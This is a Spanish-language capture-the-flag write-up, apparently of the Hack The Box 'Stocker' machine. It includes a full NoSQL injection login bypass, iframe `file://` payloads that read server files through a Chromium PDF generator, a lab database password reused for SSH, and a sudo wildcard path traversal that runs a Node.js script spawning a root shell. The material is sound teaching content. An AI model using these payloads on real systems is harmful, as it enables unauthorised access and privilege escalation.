**Sistema operativo:** Linux  
**Dificultad:** Easy   


**Vulnerabilidades y técnicas identificadas:**

- NoSQL Injection.
    
- HTML Injection.
    
- Lectura de archivos locales mediante Chromium y generación de PDF.
    
- Divulgación de información mediante errores detallados.
    
- Exposición de credenciales en el código fuente.
    
- Reutilización de contraseñas.
    
- Configuración insegura de sudoers.
    
- Path Traversal.
    
- Escalada de privilegios mediante ejecución de código Node.js como root.


## 1. Reconocimiento

### 1.1. Enumeración de puertos

Comenzamos realizando un escaneo de puertos sobre el objetivo para identificar los servicios disponibles y conocer la superficie de ataque inicial.

Primero utilizamos RustScan para detectar los puertos abiertos:

```
# Escaneamos los puertos del objetivo
rustscan -a $target --ulimit 5000 -g > scan.txt

# Extraemos los puertos encontrados
ports=$(grep -oP '\[\K[^\]]+' scan.txt)
```

Una vez identificados los puertos, utilizamos Nmap para obtener información más detallada sobre los servicios y sus versiones:

```
nmap -p"$ports" -sSVC -oN scan2.txt $target -vvv
```

**Resultado:**

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://stocker.htb
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Identificamos dos servicios abiertos:

- **22/tcp — SSH:** servicio OpenSSH 8.2p1.
    
- **80/tcp — HTTP:** servidor web Nginx 1.18.0.
    

Durante la enumeración observamos que el servidor web redirige las solicitudes al dominio `stocker.htb`. Por este motivo, debemos agregar el dominio al archivo `/etc/hosts`.

```
echo '10.129.228.197 stocker.htb' | sudo tee -a /etc/hosts
```

### 1.2. Enumeración de servicios web

Una vez configurado el dominio, utilizamos WhatWeb para identificar las tecnologías presentes en la aplicación:

```
whatweb http://stocker.htb
```

**Resultado:**

```
http://stocker.htb [200 OK] Bootstrap, Country[RESERVED][ZZ], HTML5,
HTTPServer[Ubuntu Linux][nginx/1.18.0 (Ubuntu)], IP[10.129.228.197],
Meta-Author[Holger Koenemann], MetaGenerator[Eleventy v2.0.0],
Script, Title[Stock - Coming Soon!], nginx[1.18.0]
```

La página principal muestra un sitio de presentación de una tienda de muebles. No encontramos funcionalidades que permitan interactuar directamente con la aplicación, por lo que continuamos con la enumeración de contenido y subdominios.

#### 1.2.1. Fuzzing web

Utilizamos FFUF para descubrir directorios y recursos que no se muestran directamente en la página principal:

```
ffuf -c -ic -u http://stocker.htb/FUZZ \
-w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
-H "User-Agent: Mozilla/5.0"
```

**Resultados relevantes:**

```
js                      [Status: 301]
css                     [Status: 301]
img                     [Status: 301]
fonts                   [Status: 301]
```

Los resultados corresponden principalmente a directorios utilizados para almacenar recursos estáticos de la página, como hojas de estilo, imágenes y archivos JavaScript.

No encontramos rutas adicionales que proporcionaran una superficie de ataque interesante, así que continuamos enumerando posibles subdominios.

#### 1.2.2. Enumeración de subdominios

Utilizamos FFUF para realizar Virtual Host Fuzzing. Esta técnica consiste en modificar la cabecera `Host` de las solicitudes HTTP para descubrir otros sitios alojados en el mismo servidor.

```
ffuf -c -ic -u http://10.129.228.197 \
-H 'Host: FUZZ.stocker.htb' \
-ac \
-w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

**Resultado:**

```
dev                     [Status: 302]
```

Encontramos un subdominio llamado `dev.stocker.htb`, que responde con una redirección HTTP 302.

Lo agregamos al archivo `/etc/hosts`:

```
sudo sed -i 's/stocker.htb/stocker.htb dev.stocker.htb/' /etc/hosts
```

Al acceder a `http://dev.stocker.htb`, encontramos un panel de inicio de sesión que nos permite continuar con la enumeración de la aplicación.


## 2. Explotación

### 2.1. Identificación de NoSQL Injection

Al ingresar al subdominio `dev.stocker.htb`, encontramos un formulario de autenticación.

Inicialmente probamos diferentes técnicas de inyección SQL y posibles métodos para evadir el inicio de sesión, pero no conseguimos acceder.

Por este motivo, interceptamos la solicitud mediante Burp Suite para analizar cómo se envían las credenciales al servidor.

Observamos que la aplicación utiliza una petición de autenticación y decidimos modificar el encabezado `Content-Type` para comprobar si el servidor acepta datos en formato JSON.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-1.png" style="max-width:100%; border-radius:8px;">

Al modificar el formato de la solicitud, comprobamos que el servidor procesa el contenido JSON. Esto nos permite probar operadores propios de MongoDB en los campos de autenticación.

La aplicación utiliza Node.js y posteriormente, al analizar el código fuente, identificamos que trabaja con MongoDB mediante Mongoose.

Probamos el siguiente payload:

```
{
    "username": {
        "$ne": null
    },
    "password": {
        "$ne": null
    }
}
```

El operador `$ne` significa _not equal_ (distinto de). En MongoDB permite realizar una comparación donde el valor de un campo sea diferente del especificado.

Al enviar objetos JSON en lugar de cadenas de texto, podemos intentar alterar la consulta que realiza la aplicación para comprobar si existe una validación insuficiente de los datos recibidos.

**Resultado:**

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-2.png" style="max-width:100%; border-radius:8px;">

La autenticación se realiza correctamente y conseguimos acceder al panel de la aplicación.

Esto confirma que el formulario es vulnerable a NoSQL Injection, debido a que los valores enviados por el usuario pueden llegar a utilizarse como operadores de consulta en MongoDB.

### 2.2. Enumeración de la aplicación

Después de superar el inicio de sesión, somos redirigidos al apartado de la tienda, donde podemos consultar diferentes productos y agregarlos a nuestro carrito.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-3.png" style="max-width:100%; border-radius:8px;">

Al seleccionar productos y generar una orden, observamos que la aplicación crea un documento PDF que contiene los detalles de la compra.

Esta funcionalidad resulta interesante porque el documento se genera dinámicamente a partir de los datos que enviamos a la aplicación.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-4.png" style="max-width:100%; border-radius:8px;">

Antes de intentar manipular el contenido del documento, descargamos el PDF y examinamos sus metadatos mediante ExifTool:

```
exiftool 6b31c801a37162398e5a5359.pdf
```

**Resultado:**

```
ExifTool Version Number         : 13.68
File Name                       : 6b31c801a37162398e5a5359.pdf
Directory                       : .
File Size                       : 44 kB
File Modification Date/Time     : 2026:12:27 21:23:39-05:00
File Access Date/Time           : 2026:12:27 21:23:39-05:00
File Inode Change Date/Time     : 2026:12:27 21:23:39-05:00
File Permissions                : -rw-------
File Type                       : PDF
File Type Extension             : pdf
MIME Type                       : application/pdf
PDF Version                     : 1.4
Linearized                      : No
Page Count                      : 1
Tagged PDF                      : Yes
Creator                         : Chromium
Producer                        : Skia/PDF m108
Create Date                     : 2026:12:28 02:23:09+00:00
Modify Date                     : 2026:12:28 02:23:09+00:00
```

Los metadatos muestran que el documento fue generado utilizando Chromium y Skia/PDF.

Esto nos proporciona una pista importante: la aplicación probablemente utiliza un navegador Chromium para interpretar contenido HTML y posteriormente convertirlo en un documento PDF.

Si los datos introducidos por el usuario se incorporan al HTML sin una sanitización adecuada, podríamos inyectar etiquetas HTML que sean interpretadas por el navegador durante la generación del documento.

### 2.3. HTML Injection y lectura de archivos locales

Interceptamos mediante Burp Suite la solicitud encargada de procesar las órdenes:

```
POST /api/order HTTP/1.1
Host: dev.stocker.htb
Content-Type: application/json
```

Al analizar el cuerpo JSON encontramos diferentes propiedades asociadas a los productos. Entre ellas destaca el campo `title`, cuyo contenido termina formando parte de la información presentada en el PDF.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-5.png" style="max-width:100%; border-radius:8px;">

Nuestra hipótesis es que podemos modificar el valor de `title` para introducir HTML y comprobar si el navegador lo interpreta al generar el documento.

Para realizar la prueba utilizamos un iframe.

Un iframe es una etiqueta HTML que permite incrustar otro documento o recurso dentro de una página. En este caso, podemos utilizarlo para intentar cargar archivos locales mediante el esquema `file://`.

La idea es que Chromium, al procesar el HTML de la orden, intente cargar el recurso local y lo represente dentro del PDF.

Utilizamos la siguiente prueba:

```
<iframe src="file:///etc/passwd" width="1000" height="1000"></iframe>
```

Al introducir este contenido en el campo `title`, conseguimos que el archivo `/etc/passwd` aparezca dentro del PDF generado.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-6.png" style="max-width:100%; border-radius:8px;">

Esto confirma que la aplicación presenta una vulnerabilidad de HTML Injection que, en el contexto del generador PDF, permite realizar lectura de archivos locales del servidor.

La causa es que el contenido controlado por el usuario se incorpora al HTML sin un tratamiento adecuado, permitiendo que Chromium interprete etiquetas HTML inyectadas.

### 2.4. Divulgación de información y lectura del código fuente

Después de confirmar la lectura de archivos locales, necesitamos identificar dónde se encuentra el código fuente de la aplicación y cómo está implementada la generación del PDF.

Para obtener más información, provocamos un error de sintaxis en una solicitud enviada al servidor.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-7.png" style="max-width:100%; border-radius:8px;">

La respuesta contiene información interna de la aplicación, incluyendo rutas de dependencias de Node.js:

```
/var/www/dev/node_modules/body-parser/lib/types/json.js

/var/www/dev/node_modules/raw-body/index.js
```

Esta información revela que la aplicación y sus dependencias se encuentran bajo `/var/www/dev`.

Además, el error muestra información interna del procesamiento de las solicitudes HTTP, lo que constituye una divulgación de información mediante mensajes de error detallados.

Con esta información, intentamos leer el archivo principal de la aplicación:

```
file:///var/www/dev/index.js
```

Para visualizarlo dentro del PDF, inyectamos el siguiente HTML en el campo `title`:

```
{
"title": "<div style='width:100%; overflow:visible;'><iframe id='source' src='file:///var/www/dev/index.js' style='width:1000px;height:1000px;border:none;'></iframe></div>"
}
```

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-8.png" style="max-width:100%; border-radius:8px;">

Conseguimos recuperar parte del código fuente de `index.js`, donde encontramos la configuración de conexión a MongoDB:

```
const dbURI = "mongodb://dev:IHeardPassphrasesArePrettySecure@localhost/dev?authSource=admin&w=1";
```

Esta cadena de conexión contiene información sensible:

- Usuario de MongoDB: `dev`.
    
- Contraseña: `IHeardPassphrasesArePrettySecure`.
    
- Base de datos: `dev`.
    
- Servidor: `localhost`.
    

La exposición de estas credenciales nos proporciona una posible vía de acceso al sistema.

### 2.5. Acceso inicial mediante SSH

Teniendo las credenciales encontradas en el código fuente, probamos si existe reutilización de contraseñas entre los servicios de la máquina.

Intentamos autenticarnos mediante SSH utilizando el usuario `angoose` y la contraseña obtenida:

```
ssh angoose@stocker.htb
```

La autenticación es exitosa, lo que confirma que las credenciales se reutilizan entre la base de datos y el acceso al sistema.

De esta manera conseguimos acceso inicial a la máquina como el usuario `angoose`.


## 3. Post-explotación

Una vez dentro del sistema, comenzamos a enumerar los permisos del usuario actual para identificar posibles vías de escalada de privilegios.

### 3.1. Enumeración de permisos sudo

Ejecutamos:

```
sudo -l
```

**Resultado:**

```
Matching Defaults entries for angoose on stocker:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User angoose may run the following commands on stocker:
    (ALL) /usr/bin/node /usr/local/scripts/*.js
```

Observamos que el usuario `angoose` puede ejecutar Node.js con privilegios de cualquier usuario, incluido `root`, sobre archivos JavaScript que coincidan con el patrón:

```
/usr/local/scripts/*.js
```

Esta configuración resulta interesante porque utiliza un comodín (`*`) para definir qué archivos puede ejecutar el usuario.

El problema es que este comodín también puede coincidir con separadores de directorios (`/`). Por tanto, no restringe necesariamente la ejecución a archivos ubicados directamente dentro de `/usr/local/scripts/`.

Esto abre la posibilidad de utilizar secuencias de recorrido de directorios (`../`) para alcanzar archivos JavaScript ubicados fuera del directorio autorizado.

### 3.2. Comprobación de los archivos y permisos

Primero enumeramos el contenido del directorio:

```
ls -la /usr/local/scripts/
```

**Resultado:**

```
total 32
drwxr-xr-x  3 root root 4096 Dec  6  2022 .
drwxr-xr-x 11 root root 4096 Dec  6  2022 ..
-rwxr-x--x  1 root root  245 Dec  6  2022 creds.js
-rwxr-x--x  1 root root 1625 Dec  6  2022 findAllOrders.js
-rwxr-x--x  1 root root  793 Dec  6  2022 findUnshippedOrders.js
-rwxr-x--x  1 root root 1337 Dec  6  2022 profitThisMonth.js
-rwxr-x--x  1 root root  623 Dec  6  2022 schema.js
drwxr-xr-x  2 root root 4096 Dec  6  2022 node_modules
```

Todos los archivos pertenecen a `root:root` y no tenemos permisos de lectura sobre ellos como usuario `angoose`.

También comprobamos los permisos del directorio:

```
namei -l /usr/local/scripts/
```

Los directorios pertenecen a root y no permiten escritura a nuestro usuario. Por tanto, no podemos modificar directamente los scripts existentes.

Sin embargo, no necesitamos modificar esos archivos para aprovechar la regla de sudo.

### 3.3. Explotación del comodín mediante Path Traversal

Para comprobar si podemos ejecutar un archivo JavaScript fuera del directorio permitido, creamos un archivo de prueba en nuestro directorio personal.

```
cat > /home/angoose/test.js << 'EOF'
console.log("Node.js ejecutado correctamente");
EOF
```

Comprobamos que funciona normalmente:

```
node test.js
```

**Resultado:**

```
Node.js ejecutado correctamente
```

La ruta absoluta del archivo es:

```
/home/angoose/test.js
```

Ahora debemos construir una ruta que parta desde `/usr/local/scripts/` y utilice `../` para salir de ese directorio.

La ruta utilizada es:

```
/usr/local/scripts/../../../home/angoose/test.js
```

Su resolución es la siguiente:

```
/usr/local/scripts/../../../home/angoose/test.js

/usr/local/scripts/../../..

/
```

Finalmente, llegamos a:

```
/home/angoose/test.js
```

Podemos verificarlo con:

```
realpath /usr/local/scripts/../../../home/angoose/test.js
```

**Resultado:**

```
/home/angoose/test.js
```

Esto demuestra que podemos utilizar el recorrido de directorios para alcanzar nuestro archivo fuera de `/usr/local/scripts/`.

Ahora ejecutamos el archivo mediante la regla de sudo:

```
sudo /usr/bin/node /usr/local/scripts/../../../home/angoose/test.js
```

Para comprobar los privilegios con los que se ejecuta Node.js, modificamos el contenido de `test.js`:

```
console.log("UID:", process.getuid());
console.log("EUID:", process.geteuid());
```

**Resultado:**

```
UID: 0
EUID: 0
```

¡Hemos confirmado que podemos ejecutar código JavaScript controlado por nosotros con privilegios de root!

La causa es que el comodín de la regla de sudoers permite que la ruta con `../../../` coincida con el patrón autorizado.

### 3.4. Obtención de una shell como root

Una vez confirmada la ejecución de código como root, podemos aprovechar el módulo `child_process` de Node.js para iniciar una shell interactiva.

Modificamos nuestro archivo `test.js`:

```
const { spawn } = require('child_process');

const shell = spawn('/bin/bash', ['-p'], {
    stdio: 'inherit'
});

shell.on('exit', (code) => {
    process.exit(code);
});
```

Explicación del código:

- `child_process`: módulo nativo de Node.js que permite crear procesos externos.
    
- `spawn()`: inicia un proceso nuevo.
    
- `/bin/bash`: indica que queremos iniciar una shell Bash.
    
- `-p`: permite conservar los privilegios efectivos del proceso.
    
- `stdio: 'inherit'`: comparte la entrada, salida y errores de la terminal actual, permitiéndonos interactuar con la shell.
    

Finalmente, ejecutamos nuevamente nuestro archivo utilizando la regla de sudo:

```
sudo /usr/bin/node /usr/local/scripts/../../../home/angoose/test.js
```

**Resultado:**

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-9.png" style="max-width:100%; border-radius:8px;">
